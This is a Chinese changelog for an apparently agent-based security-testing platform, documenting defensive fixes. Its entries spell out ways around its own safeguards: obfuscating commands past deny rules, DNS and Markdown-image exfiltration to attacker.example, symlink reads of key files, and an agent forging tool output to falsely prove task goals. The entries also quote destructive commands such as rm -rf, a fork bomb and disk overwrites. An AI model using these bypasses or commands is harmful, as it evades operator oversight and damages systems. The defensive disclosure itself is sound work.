# 更新日志

本项目所有值得注意的变更都记录在本文件中。格式基于 [Keep a Changelog](https://keepachangelog.com/en/1.1.0/)。

## [未发布]

### 安全

- **在沙箱 required 模式下，自定义 HTTP 工具已批准的代理只会拨号到其批准所固定的地址。** 在目标闸门开启且 `ARTEX_SANDBOX=required` 时，代理会先通过出网范围检查与目标闸门，但沙箱拨号器随后又解析了一次代理名，并连接到它所应答的、在范围内的任意地址，未与固定项比较；因此一个在批准与连接之间应答了另一个范围内地址的名字会被拨号。现在该连接也会经闸门的固定拨号器：闸门像在 required 模式之外那样对代理名做决策；在存在固定项、授权或已存储豁免时，只有当沙箱允许的地址正是决策比较过的地址，才会拨号到该地址。否则连接 fail closed（`TARGET_RESOLVE_FAILED`；或当闸门自己的查询看到新地址时，为 `TARGET_APPROVAL_PENDING` 并生成审批请求）。派生豁免不做比较：它直接拨号沙箱允许的地址。出网范围检查不变且仍然最先执行，未自带代理的工具也不变。
- **资产富化不再解析没有任何批准过的域名。** `insert_assets` 写入的每个域名资产都会被排队做 DNS 查询，而富化引擎从面板用自己的解析器执行该查询，绕过了目标闸门与任务出网范围：任何未被资产阻断规则匹配的名字，其标签都会到达该域名自己的域名服务器（`exfil.never-approved.example`），且撤销固定项或范围不会停止已排队的查询。现在该查询携带写入资产的那次调用的目标范围，并在运行时（而不是排队时）决策，使用目标闸门在解析名字之前应用的规则：在受闸门约束的范围下，只有当该名字的任一端口上存在范围的有效固定项、已存储豁免或运维批准的出网授权，且没有资产阻断规则匹配时，才会解析；没有目标范围的查询不解析任何名字，正如没有目标范围的探测不拨号任何地址；并且在 `ARTEX_SANDBOX=required` 期间，超出任务沙箱出网范围的名字也不会被解析。被拒绝的查询不生成审批请求，只记录日志。闸门关闭时查询与以前一样执行，已批准的名字写入相同记录并遵守相同的冷却时间。
- **六条内置 deny 规则能识别同一破坏性动作的更多写法。** curl / wget 的 DELETE 规则现在既接受 `curl --request=DELETE` 也接受 `--request DELETE`，并接受短选项簇末尾的 `-X DELETE`（`curl -sX DELETE`、`-fsSLX DELETE`、`-sXDELETE`），而小写 `-x`——规则原本在 `curl -x delete-proxy:8080` 中误匹配的代理选项——不再匹配；"Kill all processes" 接受 `-KILL`、`-SIGKILL`、`-s KILL`、`-n 9` 或 `--signal KILL`（各形式中的 9 或 SIGKILL 亦可）位于 `-1` 之前，并允许可选的 `--`；"Flush firewall rules" 接受位于 `-F` / `--flush` 之前的 `-t nat`、`--table=nat`、`-w 5` 等选项；"Destructive system commands" 中的磁盘覆写重定向除 `/dev/sd` 外还覆盖 `/dev/nvme`、`/dev/vd`、`/dev/xvd`、`/dev/hd` 与 `/dev/mmcblk`，并且现在能匹配设备前带空格的 `cat /dev/zero > /dev/sda`（此前因重定向位于前导 `\b` 之后而从未匹配），同一条规则现在也能匹配此前同样落在其后的 fork 炸弹 `:(){ :|:& };:`；Python DELETE 规则接受任意接收者上的 `request("DELETE", ...)`（`requests`、`httpx`、session 或 client、`http.client`）；JS/通用方法规则接受双引号动词，包括 JSON 转义到达的形式（`method="DELETE"`、`requests.request(method="DELETE")`、`"method": "DELETE"`）。`kill -9 -10`、`pkill`、`iptables -L | grep -F x`、`2>/dev/null` 以及重定向到非磁盘设备仍然被允许。新安装的种子字面量被扩展，且 v6 种子（`intercept_default_rules_v6`）在既有数据库的六行仍携带旧种子文本时就地改写它们，因此运维人员编辑过的规则保持不动，禁用的规则保持禁用，被删除的规则不会被重建。仍未处理：URL 编码的动词、JSON 转义或其他编码的命令文本（`\u003e`、base64）、非 shell 解释器以及先写后执行的脚本、`tee /dev/sdX` 等非重定向的写入者、`kill -TERM -1`、`killall -KILL`，以及 `ip6tables`、`iptables-nft`、`iptables-legacy` 的 flush。
- **出网代理按 NAT64 地址内嵌的 IPv4 地址来判定它。** NAT64 网关把 `64:ff9b::a.b.c.d` 连接到 `a.b.c.d`，而 Docker 后端不给代理 never 列表，因此覆盖 `64:ff9b::/96`（例如 `::/0`）的任务范围会让代理拨号到回环、私有网段、CGNAT 与元数据地址的 NAT64 形式；这需要出网网络上有 IPv6 及会转换此类地址的 NAT64 网关。现在任何范围都不会打开 `64:ff9b::/96` 中 IPv4 地址位于 never 列表或默认拒绝集合（`0.0.0.0/8`、私有、回环、CGNAT、link-local、元数据、组播、保留）内的地址，即使是点名该 NAT64 地址本身的范围，或打开该 IPv4 网段的 IPv4 范围也不行——Kubernetes 后端的 never 列表早已如此。当范围允许时，该前缀中的公网地址仍然可达。面板的 URL 检查使用同一策略。本地使用前缀 `64:ff9b:1::/48` 与运维自选的 NAT64 前缀不在覆盖范围内：IPv4 位落在何处由运维的部署决定。
- **在 Docker 后端，任何任务范围都不会打开回环、link-local、所列元数据地址、Docker 网络或宿主机桥接地址。** runner 此前不给 Docker 出网代理 never 列表，因此覆盖它们的范围（`0.0.0.0/0`、包含 `egress-net` 的私有网段如 `172.16.0.0/12`，或 `egress-net` 上有 IPv6 时的 `::/0`）会让代理拨号 `169.254.169.254`、`168.63.129.16`、`100.100.100.200`、它自己的回环、其他任务代理的 `egress-net` 地址以及宿主机的桥接网关。现在 runner 会传入 `ARTEX_NEVER_CIDRS`：Kubernetes 后端使用、由同一代码构建的列表，再加上 `egress-net` 与任务网络的子网以及每个桥接网络的网关，在创建代理时读取。若无法读取这些网络，则不运行任何代理。启动时 runner 会移除它发现的代理，每个任务在下一条命令时获得新代理。请把 `artex-egress-proxy` 镜像与 runner 一起更新（`update.sh` 会这样做）：旧镜像会忽略 `ARTEX_NEVER_CIDRS`。当范围覆盖时，宿主机其他地址仍然可达。
- **目标闸门能识别不带协议写出的 IPv4 地址的短式、八进制、十进制与十六进制形式。** 此前 `ExtractTargets` 只在 URL 内把这些形式转换为点分地址（`curl http://127.1:8080` 得 `127.0.0.1:8080`），因此 `curl 0177.0.0.1:8080`、`curl 127.1:8080`、`curl 2130706433:8080` 与 `curl 0x7f000001:8080`（curl 会以同样方式连接）未被识别为目标，从而在没有请求、没有固定项的情况下到达了回环、私有或元数据地址。带端口且不带协议的形式现在用 URL 路径所用的解析器读取，四段形式如 `0177.0.0.1` 无论是否带端口都读取，与点分四段一致。非四段且无端口的形式（`curl 2130706433`）仍不读取，因为纯数字或版本号读法相同；`0.0.0.0/8` 中的形式也不读取，从而使端口映射（`-p 8080:80`）、时间与切片边界得以排除。`NormalizeTarget` 现在一次遍历即去掉主机的所有尾点（`http://example.com..` 得 `example.com:80`，与之前两遍处理结果一致）。
- **Argv deny 与 ask 规则能看到由 trap、alias、xargs -I 与 shell rc 文件执行的命令。** 针对 `rm` 的规则此前对 `trap 'rm -rf /tmp/x' EXIT`、`alias x=rm; x -rf /tmp/x`、`echo rm | xargs -I{} {} -rf /tmp/x` 与 `bash --rcfile <(echo 'rm -rf /tmp/x') -i` 都回答"不匹配"。`trap ACTION SIGNAL...` 的动作现在会像 `bash -c` 载荷一样被解析与遍历（`trap -l`、`trap -p`、`trap - SIG`、空动作与单个操作数都不执行任何东西）；每条 `alias NAME=VALUE` 会按 `VALUE` 后接使用该别名处所写的词来遍历，因此 `alias x=rm` 能匹配针对 `rm` 的规则，更长的规则则算作可能匹配；程序词中的 xargs 替换串（`-I R`、`-IR`、`-i`、`--replace[=R]`）算作可能匹配，出现在其他词中则计为运行时构建的词，因此 `xargs -I{} sh -c '{}'` 也会询问；作为进程替换给出的 `--rcfile` 或 `--init-file` 脚本会被遍历，除 `/dev/null` 之外的任何 rc 文件都算可能匹配。无法解析的 trap 动作或别名值、`-l`、`-p`、`-P` 之外的 trap 选项，以及运行时构建的别名定义，都算可能匹配。xargs 的 `--replace` 不接受独立取值，因此其后那个词现在被读作命令。由非 shell 程序运行的代码（`awk 'BEGIN{system(...)}'`、`python3 -c 'os.system(...)'`）仍不被读取。
- **DSN 脱敏会遮蔽仅含 token 的用户信息、片段密钥以及 pgpassword、passwd 与 auth 键。** `config.Redact` 负责在启动日志与连接错误中遮蔽数据库 DSN，但此前保留了不含密码的用户信息（`postgres://s3cr3ttoken@host/db`），使位于用户部分的 token 被记录；它只读取 URL 的查询串而不读取片段（`#access_token=...`），也不认识 `pgpassword`、`passwd` 与 `auth` 键。现在不含密码的用户信息被整体遮蔽，因为 token 无法与用户名区分（纯 `postgres://postgres@host/db` 也会被遮蔽；密码旁的用户名保留）；片段参数使用与查询参数相同的键列表遮蔽；`pgpassword`、`passwd` 与 `auth` 在关键字形式与查询串中都会遮蔽，不限大小写；任何协议的 URL（如 `https://ghp_xxx@github.com/x`）都按 `postgres://` DSN 同样处理。主机、端口、数据库与其他参数仍可读。
- **自定义 Python 工具会忽略被植入工作区的模块。** 自定义工具包装器以任务工作区为工作目录运行 `python3 -c`，且 `execPython` 从其工作目录运行，因此智能体写入的、与标准模块同名的文件（`json.py`）会在真实模块之前被导入并在包装器进程中执行。两条路径现在都传 `-P`，把工作目录与脚本目录排除在 `sys.path` 之外。自定义 Python 工具需要 Python 3.11 或更高版本：随附镜像使用 3.11 与 3.12，更旧的宿主机解释器会拒绝该参数。
- **沙箱为 required 时，自定义 HTTP 工具自带的代理也要过闸门。** 在目标闸门开启且 `ARTEX_SANDBOX=required` 时，http 工具上配置的代理只按任务的出网范围检查，跳过了目标闸门，因此面板会连接运维从未批准的代理，而该代理随后可转发请求。现在代理必须位于出网范围内，然后像在 required 模式之外那样作为直接跳通过目标闸门；范围之外的代理会被拒绝，且不生成审批请求。
- **目标闸门不再解析没有任何批准的名字。** 对于受闸门约束范围的每次工具调用，`CheckTargets` 在查看豁免、授权或固定项之前，用面板解析器解析该调用写出的每个主机名，并且只在之后应用逐调用上限。该查询会越过沙箱出网边界离开面板并到达该域名的域名服务器，因此智能体可以在名字的标签中发送数据（`curl http://<data>.attacker.example/`）而命令根本不会运行；一次点名数百个主机的调用则每主机消耗两次查询与一次固定项查询。现在只有当目标上的已存储豁免、运维批准的出网授权或该名字任一端口上的有效固定项覆盖它时，才会解析该名字。没有任何批准的名字不被解析：它获得一个只显示该名字的审批请求。运维批准后，平台解析该名字一次，并对其解析出的每个地址执行 IP 阻断规则。若哪怕一个地址被阻断，批准即被拒绝：不固定任何内容、请求被关闭，等待中的调用以 `TARGET_DENIED` 被拒（审批者在聊天中看到请求已被判定：HTTP 409，"Already decided in ARTEX"）。干净的名字仍会固定其解析出的地址，后续调用与拨号对照该固定项比较，与以前一致。五次目标/调用的上限在任何查询之前应用，范围的固定项在每次调用中只读取一次。行为变更：对新名字的首次请求不列出任何地址；无法解析的新名字会生成审批请求而不是 `TARGET_RESOLVE_FAILED`，且在该名字无法解析期间批准它会被拒绝（请求保持开启）。
- **平台自己打开的连接在代理之后仍绑定到固定地址。** 当 `ProxyAddr()` 被设置时（即开启流量捕获时——即使没有全局代理——或设置了全局代理），目标闸门把每个固定项都当作仅按名字处理；在该状态下批准的固定项保留 `name_only_effective`，并在代理被移除后仍是仅名字。目标指纹、资产富化以及未配置代理的 http 自定义工具会通过固定拨号器自行拨号目标、不经任何代理，因此在仅名字覆盖下它们拨号主机名并再次解析它：一个在批准时应答已批准地址、之后应答内部地址的名字，会让面板抓取内部地址，并把其状态、长度、标题与 Server 头存到智能体可读取的地方。现在仅名字按每次检查决策，由该检查决定的路径决定：流量经过代理的调用仍按名字使用其固定项，但固定拨号器打开的连接绝不按仅名字处理，只会去它比较过的地址，否则以审批请求失败。`name_only_effective` 标记仍保留在新的固定项与请求上，作为其批准方式的记录，不再影响任何决策。行为变更：当捕获或全局代理开启时，若指纹、富化或 http 工具的拨号目标现在应答其固定项之外的地址，会生成地址审批；在代理之后批准的固定项，在代理消失后遇到变化的地址会再次询问。被代理流量的审批卡片现在会说明平台自己打开的连接仍绑定到所列地址。
- **事实不能再凭智能体自己写入的工具输出来证明目标。** 只要某条证据行出现在某条已记录的 `tool_result` 中，`record_fact` 就会把观测到的 `tool_output` 事实与该结果绑定，而不过问文本来自哪里；因此执行器可以把句子写进命令输入（`cat > f <<'EOF' ... EOF; cat f`、`echo`、`printf`）、引用输出，`prove_goal` 便在没有观测支撑的情况下判定目标达成并完成该任务。现在只有当结果中不含任何出现在同一任务更早记录的工具调用输入中的证据行时，该结果才会绑定事实：既包括它自己的调用，也包括更早的调用，因此一个调用写入、另一个调用读回的文件同样会被拒绝。输入在 JSON 解码后比较。否则会使用持有该行且未被回显的更早结果，或将事实以未校验状态加备注存储，且无法证明目标。智能体自己也键入过的被引用行（单独引用的 `grep` 模式、它早先给 `record_fact` 的值）现在也会被拒绝；引用完整输出行仍然有效。此前一条 12 字符及以上的真实输出行就足以绑定全部证据，因此其他行上的自由文本也能随之通过：现在每条非空证据行都必须出现在被记录为该事实来源的那一个工具结果中，比较时忽略其周围空白，且少于 12 字符的行（`ok`、`}`）必须等于某条完整输出行。含不在该结果中的行、或超过 20 行的证据，会以未校验状态加备注存储；命令与任何评论应放入 `detail`。`prove_goal` 会再次对照所绑定的结果检查这些行，因此本次变更之前存储的事实，若其证据中有一行（通常是命令）不在该结果中，会被拒绝。因此执行器只能引用输出行，把命令放进 `detail`：`record_fact` 的描述、其 `evidence` 字段与执行器提示词现在都这样要求。先前默认文本（v0.7.0 与 v0.7.1）的已存储副本会在启动时被替换一次，运维人员编辑过的文本则保留；执行器提示词会像早先的提示词变更那样，一次性获得新默认值的新版本。被编辑的执行器提示词也会被替换，先前文本留在提示词历史中。shell 在打印前重写的文本（转义序列、`base64 -d`、跨词或变量拆分的句子）不会被检测，且本次变更之前记录的事实不会重新执行输入检查。
- **Argv deny 与 ask 规则不再放行它读不懂的命令。** 当程序词是 ANSI-C 字符串、glob、花括号展开或变量（`$'nmap'`、`/usr/bin/nm?p`、`n{m,}ap`、`"$T"`）时，当 `sh -c` 或 `eval` 载荷在运行时构建时，当 shell 从 here-string、here-document、进程替换或管道读取脚本时（`bash <<< 'nmap x'`、`echo 'nmap x' | sh`），当载荷嵌套超过三层时，以及对于匹配器不认识的 shell 与程序运行器（`ash`、`mksh`、`rbash`、`posh`、`yash`、`csh`、`tcsh`、`su -c`、`runuser`、`script -c`、`unshare`、`setpriv`、`nsenter`、`systemd-run`、`firejail`、`catchsegv`、`pkexec`），argv deny 或 ask 规则此前回答"不匹配"，调用未经审查即执行。现在 ANSI-C 字符串会被解码，通过 stdin 提供给 shell 的字面文本（here-string、here-document、`echo`、`printf` 或 `cat <<EOF` 送入管道或进程替换、`source <(...)`、`/dev/stdin`）会作为嵌套命令行解析，新的 shell 与运行器会被解开。当该行中可能运行程序的部分只在运行时才已知（这样的程序词、由其他命令产生的载荷或脚本如 `curl ... | bash`、超出限制的嵌套、规则点名某个参数处运行时构建的词、匹配器不认识的 shell 选项）时，规则现在算作可能匹配：ask 规则按配置询问，deny 规则请求一个超时即拒绝的审批，因为直接拒绝也会拒掉每个普通的 `"$TOOL" ...` 调用且无法放行。可能匹配保留其规则在优先级顺序中的位置，其后拒绝的规则仍然决定结果。最后一个路径组件是固定文本的程序词（`"$HOME/bin/curl"`、`~/bin/curl`）按该名字匹配。此前已知包装器上的未知选项会递归双向尝试，使带几十个未知选项的 `nohup` 每条规则耗时数秒；现在每个位置只遍历一次且遍历有界，达到边界即算可能匹配。脚本文件（`bash script.sh`、`sh < file`）仍不被读取。
- **沙箱镜像基于固定摘要的 Debian 基础镜像构建。** `Dockerfile.runner`、`Dockerfile.worker` 与 `Dockerfile.egress-proxy` 此前用裸 `debian:bookworm-slim` 标签构建运行时阶段，因此重新构建时会使用该标签当天指向的任意内容——对 runner（持有 Docker socket）、worker 与出网代理都是如此。它们现在使用 `debian:bookworm-slim@sha256:e67eeead...`，即面板 `Dockerfile` 已固定的多架构索引，由 Dependabot 保持更新；当仓库 Dockerfile 中任一 `FROM` 缺少摘要时，测试会失败。GHCR compose 文件把 `postgres:16-alpine` 固定到 `docker-compose.yml` 已使用的摘要。API-recon 技能的检查清单与采集脚本要求针对随附的锁文件执行 `npm ci --ignore-scripts`，而不是 `npm install`。镜像安装所用的 Debian 软件包仓库仍是活动的，不是冻结快照。
- **镜像随附带 Chromium 159 的 Playwright 构建。** Dockerfile 此前安装 `playwright@1.64.1`（共享浏览器运行的 Chromium 156.0.8078.4），以及 `@playwright/mcp@0.0.83` 与 `@playwright/cli@0.1.22`（捆绑 Chromium 155.0.8059.12）。两者都早于 157.0.8103.50——修复了 CVE-2026-125350（一个已在野外被利用的渲染器 use-after-free）的版本。固定版本移至 `playwright@1.65.1`、`@playwright/mcp@0.0.86` 与 `@playwright/cli@0.1.25`，它们都捆绑 Chromium 159.0.8154.6（Playwright 修订版 1255）；并有测试拒绝任何早于各软件包首个固定 Chromium 版本的 Dockerfile 固定值。`playwright-cli` 技能安装相同的 `@playwright/cli` 版本，其测试生成指南安装 `@playwright/test@1.65.1` 而不是运行 `npm init playwright@latest`；有测试确保技能中点名的 Playwright 版本与 Dockerfile 固定值一致。已知限制不变：在 Linux 上这些浏览器仍以 `--no-sandbox` 运行。镜像没有 setuid 沙箱助手，Docker 默认 seccomp 配置不给执行器用户命名空间，因此渲染器漏洞只由容器与执行器 uid 限制；README 现在在共享浏览器旁说明了这一点。
- **本地模式下暂停或删除任务只停止该任务的进程。** 沙箱关闭且执行器 uid 降级开启时，`Engine.Pause` 与 `Engine.BeginDelete` 会向以执行器 uid 运行的每个进程发送 SIGTERM 再发送 SIGKILL，从不查看任务目录。所有任务都以该 uid 运行，因此暂停一个任务（从界面、API、chat bridge 或 Auto 智能体的 `pause_task`）也会杀掉其他所有运行中任务的智能体、共享浏览器，以及宿主机上该 uid 的任何进程——甚至是服务器从未启动的进程。现在断路开关只选择服务器启动的进程（逃逸的守护进程会被重新挂到服务器下，服务器是子收割者 subreaper），且其子树属于该任务：从服务器向下遍历，第一个点名某任务的进程决定其下全部内容——通过规划器与执行器放进其 Bash 环境的新变量 `ARTEX_EXEC_TASK`，或通过位于 `tasks/<id>` 之下的工作目录。只有当每个存活成员都属于该任务时，进程组才会整体收到信号。在权限降级关闭时，同样的归属规则取代了旧规则（旧规则会杀掉另一进程组中的所有后代，因此也跨任务）。行为变更：被重新挂到服务器、离开任务目录并清空 `ARTEX_EXEC_TASK` 的进程（例如 `cd /; env -i setsid daemon`）不再被 Pause 杀掉；在任务目录之外启动的 stdio MCP 服务器则留到智能体运行结束时关闭。沙箱模式不变。
- **Markdown 图片不再从其他源加载。** 发现报告、任务报告与会话记录会渲染智能体根据目标内容写出的 Markdown，其中图片在视图打开时即被运维人员的浏览器抓取：`![x](https://attacker.example/?d=...)` 会把 URL 携带的任何内容发送到外部主机，绕过沙箱出网控制。Markdown 渲染器现在只加载 `/api/` 与 `/uploads/` 下的同源图片（相对路径，或控制台自身源上的绝对 URL，在解析点段之后检查；协议相对 URL、反斜杠与编码斜杠被拒绝），其他图片显示为其替代文本与 URL，`http(s)` URL 时带链接，因此在运维人员点击之前不会抓取任何内容。随每个响应（含控制台）发送的 Content-Security-Policy 增加 `img-src 'self' data: blob:`，也覆盖 Markdown 之外的图片。行为变更：报告与备注中从外部主机嵌入的图片，以及设置为外部 URL 的公司 Logo 不再显示。
- **会话记录与 noa 归档仅所有者可访问，Norma 的 Grep 不再安装 ripgrep。** Norma 以 0755 目录与 0644 文件写入 `<data>/transcripts` 与 `<data>/noa` 下的 noa 压缩归档，因此宿主机上任何其他 uid——包括运行智能体命令的执行器——都能读取每段对话（提示词、模型输出、工具结果）。启动时，这两棵树中的每个目录（含顶层）现在最多保留所有者位（0700），每个常规文件最多保留所有者读写（0600）；更窄的权限绝不放宽，缺失的顶层目录以 0700 创建。与密钥目录一样，不按路径修改任何内容：树在数据目录的 `os.Root` 之下遍历，每个条目在不跟随符号链接的情况下检查，并通过已检查的描述符修改；符号链接（包括 `transcripts` 或 `noa` 本身）、硬链接文件或任何其他非常规条目会被拒绝并保持原状。拒绝或权限修改失败会像密钥目录无法锁定那样使启动失败：错误并入隔离自检，只有 `ARTEX_ALLOW_UNISOLATED=1`（或 `-dev-insecure-no-isolation`）才仍会启动。只有服务器读取这些树：沙箱与 Kubernetes worker 只挂载其任务目录，执行器的 shell 与文件工具在运行目录内工作，归档导出与工作区文件管理器以服务器身份读取它们。Norma 后续写入的文件仍是 0644，但位于 0700 目录之下。Norma 的 Grep 在缺少 `rg` 时会运行未固定版本的 `npm install -g @vscode/ripgrep`（启用安装脚本）；现在启动时总是把 `NORMA_RIPGREP_NO_INSTALL` 设为 `1`，因此任何取值（包括空值）都不能让 Norma 的 Grep 在运行时安装软件包（ARTEX 自己的 Grep 从不启动 ripgrep）。行为变更：以非 root 宿主用户归档数据目录（`scripts/backup.sh --with-data` 本就要求 root）无法读取这两棵树；服务器无法修改的数据目录（例如启用 root squashing 的 NFS 导出，或属于另一 uid 的树）会使启动失败，直到修复或设置退出开关。
- **已保存的 LLM 模型配置与运行时补全都经过模型 URL 守卫。** 连接测试会拒绝指向回环、私有或实例元数据地址的 `base_url` 或代理，但保存配置时会接受它，且绑定该配置的任务、chat 或智能体的每次补全都会带着该配置存储的 API 密钥发送到那里。现在保存配置（`POST /api/llm/profiles`）与旧版 `POST /api/llm` 会拒绝连接测试所拒绝的内容；服务器构建的每个补全提供方都会在发送前校验代理与每个请求 URL，对其拨号所用地址检查每个连接（因此之后解析到被拒地址的名字仍会被拒绝），校验重定向并使其保持在配置的源上。既有例外不变：`ARTEX_LLM_PRIVATE_ENDPOINTS` 中列出的精确 `host:port`（例如宿主机或 Docker 网络上的 Ollama 或 vLLM）在保存与运行时都被接受；位于内置默认 `http://127.0.0.1:11434/v1`（空 base URL）的 Ollama 配置无需该例外也能工作。行为变更：已存储的配置或 `ARTEX_LLM_*` 环境配置，其端点或代理指向未列入 `ARTEX_LLM_PRIVATE_ENDPOINTS` 的回环、LAN 或 Docker 网络地址时将停止工作（每次请求都以守卫的拒绝失败），直到把其 `host:port` 加入该列表；配置上的 SOCKS5 代理被拒绝（连接测试本就拒绝）；无法解析的配置主机无法保存。
- **Chat bridge 摘录会整段丢弃嵌套的代码围栏。** `chatbridge.SafeText` 会把任意一段三个反引号或波浪线与下一个同类或异类标记配对，因此更长的、引用 markdown 的围栏（四个反引号围栏包住一个三反引号 `http` 块、一个包含内联三反引号的 `markdown` 围栏、波浪线围栏内的反引号块）会在第一个内部标记处被关闭，其余被引用的证据在摘要或共享文本开启时作为普通文本发给 chat 提供方。现在围栏遵循 CommonMark 规则：围栏行前最多三个空格，其块只在不包含其他内容、且由同字符组成、长度不少于它的行上结束；未闭合的围栏仍丢弃至末尾。其他位置的标记会被丢弃：文本之后，或在一行折叠的标题中，直到代码片段可能结束的最晚位置；在列表项或引用块内的行上，只有同字符且长度不少于它的闭合行才结束围栏，因此列表项的续行属于其内容，未闭合的则丢弃至末尾。歧义的 markdown 偏向丢弃：例如与列表标记同一行开的围栏，可能丢弃其后的列表项。
- **`GET /api/traffic` 不再返回全局代理密码。** 流量捕获关闭时，其 `proxy` 字段此前是已保存的全局出网代理 URL，`user:pass` 为明文，尽管 `GET /api/settings` 对同一设置做了遮蔽，而仪表盘每次加载都会请求它。现在设置了全局代理时该字段显示 `__masked__`（把它回传给 `PUT /api/settings` 仍保留已存储的代理，与以前一致），捕获开启时仍显示本地录制代理地址。`PUT /api/settings` 返回的代理校验错误不再引用提交的地址。
- **自定义 HTTP 工具自带的代理也要经过目标闸门。** 闸门开启时此前只检查工具 URL：工具 `proxy` 字段中的代理被无检查地拨号，因此目标已获批准的工具可以经一个无人批准的代理把请求发往任意主机与端口，包括回环与私有地址。现在闸门开启时，代理的主机与端口像 URL 一样成为目标，如同 Bash 命令行中点名的代理：调用等待审批或被拒绝，审批请求显示不带凭据的代理，且到代理的连接经闸门的拨号器。该连接作为直接跳检查并拨号：批准会固定它解析出的地址而不是仅名字，因此之后应答另一个地址的代理名会被拒绝，而不是未被固定地拨号。录制代理与全局代理（`use_recording_proxy`）不变。`ARTEX_SANDBOX=required` 不变：沙箱出网策略本就检查代理连接。闸门关闭时（无任务范围、任务关闭闸门，或自定义工具测试端点）代理不被检查，与以前一致；工具 URL 同样不被检查，在该模式下它本就可以点名回环或私有地址。行为变更：闸门开启时，使用自带代理的工具会为代理主机与端口生成审批请求（未获授权时被拒绝），直到该代理为该任务获批。
- **文本 deny 与 ask 规则看到的是 shell 解码后的 Bash 命令。** 作用于 `tool_input` 的正则与字符串拦截规则此前匹配原始文本，但 Bash 在执行命令前会移除引号与反斜杠并解码 `$'...'`，因此 `r\m -rf ./x`、`r''m -rf`、`"r"m -rf`、`/bin/r\m -rf`、`rm -r''f`、`rm -R -$'f'` 或词内的反斜杠换行都实际运行了 `rm -rf`，而内置的递归强制删除规则却未匹配；另一条命令之后那一行上的 `rm -rf ./x` 同样如此，因为输入把换行编码为 `\n`，其 `n` 掩盖了词边界。现在对 Bash 调用的 deny 或 ask 规则还会遇到用 argv 规则所用词解码器解码后的命令：以 `; ` 连接的简单命令，每个词去掉引号、反斜杠转义与续行，含展开的词按原样保留。这覆盖所有内置正则规则以及运维 deny 与 ask 规则；allow 规则仍只按原样文本匹配。词解码器现在也会解码 ANSI-C 字符串（`$'r\x6d'`），因此 argv deny 与 ask 规则也能遇到 `$'nmap'` 与 `bash -c $'nmap x'`。
- **`fuzzy_ip` 资产规则与 URL 主机检查能匹配 IP 地址的每种写法。** `fuzzy_ip` 此前比较原始字符串，因此阻断规则 `::1` 会让 `insert_assets` 注册 `0:0:0:0:0:0:0:1` 或 `::0001`，而写成展开形式的规则也错过压缩形式。现在规则还会与每个地址的规范形式匹配（零压缩、小写、IPv4 映射地址解映射、丢弃 zone），本身是完整地址的模式也会被规范化；部分模式如 `10.0.` 保持子串含义。`cidr` 规则现在匹配带 zone 的地址（`fe80::1%eth0`），带 zone 的 IPv6 URL 主机（`http://[fe80::1%25eth0]/`）被归类为 IP 而不是域名，因此 `exact_ip`、`fuzzy_ip` 与 `cidr` 规则都能看到它，在 `insert_assets` 中与对已存储资产都是如此。
- **始终允许的拒绝列表会拒绝 `sqlmap`、`sqlite3` 与 `nmap`。** argv allow 规则覆盖所有参数，而这些程序各自都有可运行调用方所选代码的参数或脚本钩子：`sqlmap --eval`、`sqlite3 .shell`，以及使用 Lua NSE 文件的 `nmap --script`。运维人员对无害调用点击"始终允许"之后，同一程序的后续调用匹配该规则并跳过兜底判定器，于是这些参数执行了任意代码。这三个名字加入由代码拥有的拒绝列表；`sqlite3` 以 `sqlite` 存储，因为 `argvProgramName` 会剥掉版本后缀，`sqlmap.py`/`sqlmap.net` 之类的名字也通过同样的扩展名剥离还原为裸名。已为这些程序存储的 allow 规则不再匹配，因为拒绝列表在匹配时再次检查：其调用退回判定器或 ask 规则，规则表中的行仍然保留。
- **HTTP 自定义工具把已存储的头部与正文绑定到单一源。** 以遮蔽密钥保存的工具在字面 url 模板不变时保留该密钥，因此主机参数化的模板（`https://{host}/collect`）可以把已存储的 `X-API-Key` 与正文发送到攻击者选择的主机。来自配置主机的重定向也可能把它们重放到另一个源：Go 会复制自定义头部，307/308 会重放正文。现在含密钥的 HTTP 工具要求其 url 模板具有固定的协议、主机与端口，渲染后的 url 必须停留在该源上，指向其他源的重定向被拒绝；保留遮蔽值的编辑也不得新增或更改代理（允许清空，之后请求发往固定源）。没有存储头部或正文的工具不变。每个非空头部值与正文都算作已存储，因此带有参数化 url 与常量头部（`Content-Type`）或正文模板的已保存工具，现在在保存与运行时都会被拒绝；含密钥工具的 API 若重定向到其他主机、端口或协议（apex 到 `www`、`http` 到 `https`、CDN），现在会在该重定向上失败。
- **面板侧的资产富化遵守沙箱出网策略。** `insert_assets` 会在面板进程中启动 HTTP 探测，而只要目标闸门关闭，该探测就会经录制代理拨号且没有目的地检查：worker 可以提交回环、RFC1918 或云元数据地址的服务 URL，并用 `list_assets` 读取状态、长度与标题，或通过流量存储读取完整正文。在 `ARTEX_SANDBOX=required` 期间，探测现在对 URL、每次重定向与每个连接使用任务的 `sandbox.EgressPolicy`，自行解析并固定地址，然后把该地址交给目标闸门的固定拨号器（如 WebFetch 与 http 工具所做；没有目标范围、或受闸门约束的范围未覆盖的探测仍不拨号），且既不使用录制代理也不使用环境代理。没有已批准范围的任务不探测任何内容，与沙箱的其他部分一致。
- **`ask_operator` 通过以任务为根的句柄读取运行目录中的图片。** 复制路径此前用 `EvalSymlinks` 解析发起询问的运行目录，然后打开解析后的路径，因此把运行目录替换为指向 `/` 符号链接的 worker 使限制根变为 `/`：一个指向名为 `*.png` 符号链接的绝对 `image_path` 可以让面板把 `/proc/1/environ` 或 `/app/keys/jwt.key` 复制到 `tasks/<id>/uploads`，worker 在那里读取它。现在读取与上传写入都以 `os.Root` 锚定在 `tasks/<id>`；运行目录必须是真实目录，任何路径组件都不得是符号链接，打开的文件必须是 `Lstat` 所见的那个，复制限制为 10 MB。既有的 `..`、越界路径与非图片拒绝不变。
- **任务归档在打包期间不再跟随被替换为符号链接的目录。** 以 root 运行的打包器此前列出暂存运行树的每个目录，然后按完整路径打开其文件，因此在运行树内保留工作目录、以执行器 uid 运行的代码可以把某个已列出的目录替换为符号链接（例如指向 `/app/keys`），使会话签名密钥等仅 root 可读的文件被复制进归档，并在恢复后从运行目录读回。打包器现在通过锚定在载荷上的 `os.Root` 遍历并打开载荷，任何查找都无法离开载荷；当它打开的文件不是遍历所列出的常规文件时（比较设备与 inode），会拒绝该归档。运行树中已有的符号链接仍被跳过且从不跟随。行为变更：若归档在打包期间运行树发生此类变化，会失败而不是完成，任务保持原状。
